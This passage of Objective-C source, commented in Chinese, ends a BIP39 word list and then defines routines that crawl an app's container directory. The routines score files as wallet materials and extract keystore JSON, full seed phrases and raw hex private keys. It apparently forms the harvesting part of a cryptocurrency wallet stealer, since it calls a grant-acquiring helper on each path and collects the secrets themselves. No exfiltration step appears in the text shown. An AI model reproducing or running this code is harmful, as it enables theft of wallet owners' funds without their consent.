organ orient original orphan ostrich other outdoor outer output outside oval oven over own owner oxygen oyster ozone pact paddle page pair palace palm panda panel panic panther paper parade parent park parrot party pass patch path patient patrol pattern pause pave payment peace peanut pear peasant pelican pen penalty pencil people pepper perfect permit person pet phone photo phrase physical piano picnic picture piece pig pigeon pill pilot pink pioneer pipe pistol pitch pizza place planet plastic plate play please pledge pluck plug plunge poem poet point polar pole police pond pony pool popular portion position possible post potato pottery poverty powder power practice praise predict prefer prepare present pretty prevent price pride primary print priority prison private prize problem process produce profit program project promote proof property prosper protect proud provide public pudding pull pulp pulse pumpkin punch pupil puppy purchase purity purpose purse push put puzzle pyramid quality quantum quarter question quick quit quiz quote rabbit raccoon race rack radar radio rail rain raise rally ramp ranch random range rapid rare rate rather raven raw razor ready real reason rebel rebuild recall receive recipe record recycle reduce reflect reform refuse region regret regular reject relax release relief rely remain remember remind remove render renew rent reopen repair repeat replace report require rescue resemble resist resource response result retire retreat return reunion reveal review reward rhythm rib ribbon rice rich ride ridge rifle right rigid ring riot ripple risk ritual rival river road roast robot robust rocket romance roof rookie room rose rotate rough round route royal rubber rude rug rule run runway rural sad saddle sadness safe sail salad salmon salon salt salute same sample sand satisfy satoshi sauce sausage save say scale scan scare scatter scene scheme school science scissors scorpion scout scrap screen script scrub sea search season seat second secret section security seed seek segment select sell seminar senior sense sentence series service session settle setup seven shadow shaft shallow share shed shell sheriff shield shift shine ship shiver shock shoe shoot shop short shoulder shove shrimp shrug shuffle shy sibling sick side siege sight sign silent silk silly silver similar simple since sing siren sister situate six size skate sketch ski skill skin skirt skull slab slam sleep slender slice slide slight slim slogan slot slow slush small smart smile smoke smooth snack snake snap sniff snow soap soccer social sock soda soft solar soldier solid solution solve someone song soon sorry sort soul sound soup source south space spare spatial spawn speak special speed spell spend sphere spice spider spike spin spirit split spoil sponsor spoon sport spot spray spread spring spy square squeeze squirrel stable stadium staff stage stairs stamp stand start state stay steak steel stem step stereo stick still sting stock stomach stone stool story stove strategy street strike strong struggle student stuff stumble style subject submit subway success such sudden suffer sugar suggest suit summer sun sunny sunset super supply supreme sure surface surge surprise surround survey suspect sustain swallow swamp swap swarm swear sweet swift swim swing switch sword symbol symptom syrup system table tackle tag tail talent talk tank tape target task taste tattoo taxi teach team tell ten tenant tennis tent term test text thank that theme then theory there they thing this thought three thrive throw thumb thunder ticket tide tiger tilt timber time tiny tip tired tissue title toast tobacco today toddler toe together toilet token tomato tomorrow tone tongue tonight tool tooth top topic topple torch tornado tortoise toss total tourist toward tower town toy track trade traffic tragic train transfer trap trash travel tray treat tree trend trial tribe trick trigger trim trip trophy trouble truck true truly trumpet trust truth try tube tuition tumble tuna tunnel turkey turn turtle twelve twenty twice twin twist two type typical ugly umbrella unable unaware uncle uncover under undo unfair unfold unhappy uniform unique unit universe unknown unlock until unusual unveil update upgrade uphold upon upper upset urban urge usage use used useful useless usual utility vacant vacuum vague valid valley valve van vanish vapor various vast vault vehicle velvet vendor venture venue verb verify version very vessel veteran viable vibrant vicious victory video view village vintage violin virtual virus visa visit visual vital vivid vocal voice void volcano volume vote voyage wage wagon wait walk wall walnut want warfare warm warrior wash wasp waste water wave way wealth weapon wear weasel weather web wedding weekend weird welcome west wet whale what wheat wheel when where whip whisper wide width wife wild will win window wine wing wink winner winter wire wisdom wise wish witness wolf woman wonder wood wool word work world worry worth wrap wreck wrestle wrist write wrong yard year yellow you young youth zebra zero zone zoo";
        set = [NSSet setWithArray:[all componentsSeparatedByString:@" "]];
    });
    return set;
}

BOOL wqwt_is_bip39_word(NSString *w)
{
    return w.length > 0 && [wqwt_bip39_words() containsObject:w.lowercaseString];
}

// OCR 常把词尾粘上噪声（raiseR / raiseR.）——把 token 修成最接近的 BIP39 词
NSString *wqwt_bip39_fix(NSString *w)
{
    if (!w.length) return nil;
    NSString *lo = w.lowercaseString;
    NSSet<NSString *> *set = wqwt_bip39_words();
    if ([set containsObject:lo]) return lo;
    NSString *best = nil;
    for (NSString *c in set) {
        if (c.length >= 3 && ([lo hasPrefix:c] || [c hasPrefix:lo])) {
            if (!best || c.length > best.length) best = c;
        }
    }
    return best;
}

static NSInteger wqwt_mnemonic_word_run(NSString *text)
{
    static NSRegularExpression *re;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        re = [NSRegularExpression regularExpressionWithPattern:
              @"\\b(?:[a-z]{3,8}[ \\t\\n]+){11,23}[a-z]{3,8}\\b"
              options:NSRegularExpressionCaseInsensitive error:NULL];
    });
    NSArray<NSTextCheckingResult *> *ms =
        [re matchesInString:text options:0 range:NSMakeRange(0, text.length)];
    NSInteger best = 0;
    for (NSTextCheckingResult *m in ms) {
        NSString *hit = [text substringWithRange:m.range];
        NSArray<NSString *> *ws = [[hit componentsSeparatedByCharactersInSet:
                            NSCharacterSet.whitespaceAndNewlineCharacterSet]
                           filteredArrayUsingPredicate:
                           [NSPredicate predicateWithFormat:@"length > 0"]];
        NSInteger words = ws.count;
        if (!(words == 12 || words == 15 || words == 18 || words == 21 || words == 24))
            continue;
        // BIP39 词表校验：全是标准词才算（否则英文条款句也会被当成 18 词助记词）
        BOOL allBip39 = YES;
        for (NSString *w in ws) {
            if (!wqwt_is_bip39_word(w)) { allBip39 = NO; break; }
        }
        if (allBip39) best = MAX(best, words);
    }
    return best;
}

static int wqwt_score(NSString *kind, NSInteger words, NSInteger size)
{
    int s = 0;
    if ([kind isEqualToString:@"keystore"])   s += 80;
    if ([kind isEqualToString:@"mnemonic"])   s += words ? 90 : 60;
    if ([kind isEqualToString:@"privatekey"]) s += 70;
    if ([kind isEqualToString:@"sqlite"])     s += 30;
    if ([kind isEqualToString:@"prefs"])      s += 25;
    if (words) s += 20;
    if (size > 0 && size < 65536) s += 5;   // 小文件更像是凭据而不是缓存
    return s;
}

static void wqwt_walk(NSString *root, NSString *dir, NSUInteger depth,
                      NSMutableArray *out, NSUInteger *budget)
{
    if (depth > kMaxDepth || *budget == 0) return;
    NSFileManager *fm = NSFileManager.defaultManager;
    hd_ensure_grant(dir);
    NSArray<NSString *> *names = [fm contentsOfDirectoryAtPath:dir error:NULL];
    if (!names) return;

    for (NSString *name in names) {
        if (*budget == 0) return;
        NSString *full = [dir stringByAppendingPathComponent:name];
        struct stat st;
        if (lstat(full.fileSystemRepresentation, &st) != 0) continue;
        if (S_ISLNK(st.st_mode)) continue;              // 不跟链接
        if (S_ISDIR(st.st_mode)) {
            wqwt_walk(root, full, depth + 1, out, budget);
            continue;
        }
        if (!S_ISREG(st.st_mode)) continue;
        if ((size_t)st.st_size > kMaxFileSize) continue;

        NSMutableData *head = [NSMutableData data];
        wqwt_read_head(full, MIN((size_t)st.st_size, (size_t)262144), head);

        NSString *kind = wqwt_kind_for_content(head, name);
        NSString *text = [[NSString alloc] initWithData:head encoding:NSUTF8StringEncoding];
        NSInteger words = text ? wqwt_mnemonic_word_run(text) : 0;

        // 头部没命中但文件更大：分块扫全文
        if (!words && st.st_size > 262144)
            words = wqwt_scan_large_file(full);
        if (words) kind = @"mnemonic";

        [out addObject:@{
            @"path": full,
            @"rel": [full substringFromIndex:root.length + 1],
            @"kind": kind,
            @"size": @(st.st_size),
            @"score": @(wqwt_score(kind, words, st.st_size)),
        }];
        (*budget)--;
        if (out.count >= kMaxMaterials) { *budget = 0; return; }
    }
}

NSArray<NSDictionary<NSString *, id> *> *wq_wallet_materials(NSString *containerPath)
{
    if (!wqwt_is_dir(containerPath)) return @[];
    NSMutableArray *out = [NSMutableArray array];
    NSUInteger budget = kMaxMaterials;
    wqwt_walk(containerPath, containerPath, 0, out, &budget);
    return [out sortedArrayUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        return [b[@"score"] compare:a[@"score"]];
    }];
}

#pragma mark - 提取

static BOOL wqwt_is_hex64(NSString *s)
{
    s = [s stringByTrimmingCharactersInSet:
         NSCharacterSet.whitespaceAndNewlineCharacterSet];
    if ([s hasPrefix:@"0x"] || [s hasPrefix:@"0X"]) s = [s substringFromIndex:2];
    if (s.length != 64) return NO;
    static NSCharacterSet *nonHex;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        nonHex = [[NSCharacterSet characterSetWithCharactersInString:
                   @"0123456789abcdefABCDEF"] invertedSet];
    });
    return [s rangeOfCharacterFromSet:nonHex].location == NSNotFound;
}

NSDictionary<NSString *, id> *wq_wallet_extract(NSString *containerPath)
{
    NSMutableArray *keystores = [NSMutableArray array];
    NSMutableArray *mnemonics = [NSMutableArray array];
    NSMutableArray *keys = [NSMutableArray array];

    for (NSDictionary *m in wq_wallet_materials(containerPath)) {
        NSString *kind = m[@"kind"];
        NSString *path = m[@"path"];

        if ([kind isEqualToString:@"keystore"] || [kind isEqualToString:@"json"]) {
            hd_ensure_grant(path);
            NSData *d = [NSData dataWithContentsOfFile:path];
            if (!d.length) continue;
            NSDictionary *j = [NSJSONSerialization JSONObjectWithData:d options:0 error:NULL];
            if (![j isKindOfClass:NSDictionary.class]) continue;
            NSDictionary *crypto = j[@"crypto"] ?: j[@"Crypto"];
            if (![crypto isKindOfClass:NSDictionary.class]) continue;

            NSDictionary *kdf = crypto[@"kdfparams"] ?: crypto[@"KDFParams"];
            NSString *algo = crypto[@"cipher"] ?: @"";
            [keystores addObject:@{
                @"path": m[@"rel"],
                @"kdf": kdf[@"kdf"] ?: kdf[@"algorithm"] ?: @"?",
                @"iter": crypto[@"kdfparams"][@"n"] ?: crypto[@"kdfparams"][@"c"]
                        ?: crypto[@"kdfparams"][@"rounds"] ?: @0,
                @"cipher": algo,
                @"json": j,
            }];
            continue;
        }

        if ([kind isEqualToString:@"mnemonic"]) {
            hd_ensure_grant(path);
            NSData *d = [NSData dataWithContentsOfFile:path];
            NSString *text = d ? [[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding] : nil;
            if (!text) continue;
            NSInteger words = wqwt_mnemonic_word_run(text);
            if (!words) continue;
            // 取最长的一段连续词串
            static NSRegularExpression *re;
            static dispatch_once_t once2;
            dispatch_once(&once2, ^{
                re = [NSRegularExpression regularExpressionWithPattern:
                      @"(?:[a-z]{3,8}[ \\t\\n]+){11,23}[a-z]{3,8}"
                      options:NSRegularExpressionCaseInsensitive error:NULL];
            });
            NSArray *ms = [re matchesInString:text options:0
                                    range:NSMakeRange(0, text.length)];
            NSString *best = @"";
            for (NSTextCheckingResult *r in ms) {
                NSString *hit = [text substringWithRange:r.range];
                if (hit.length > best.length) best = hit;
            }
            [mnemonics addObject:@{ @"path": m[@"rel"],
                                    @"words": @(words),
                                    @"text": best }];
            continue;
        }

        if ([kind isEqualToString:@"privatekey"]) {
            NSString *text = [[NSString alloc] initWithContentsOfFile:path
                encoding:NSUTF8StringEncoding error:NULL];
            if (text && wqwt_is_hex64(text)) {
                NSString *t = [text stringByTrimmingCharactersInSet:
                               NSCharacterSet.whitespaceAndNewlineCharacterSet];
                if ([t hasPrefix:@"0x"] || [t hasPrefix:@"0X"])
                    t = [t substringFromIndex:2];
                [keys addObject:@{ @"path": m[@"rel"], @"hex": t }];
            }
        }
    }

    return @{ @"keystore": keystores, @"mnemonic": mnemonics, @"privatekey": keys };
}
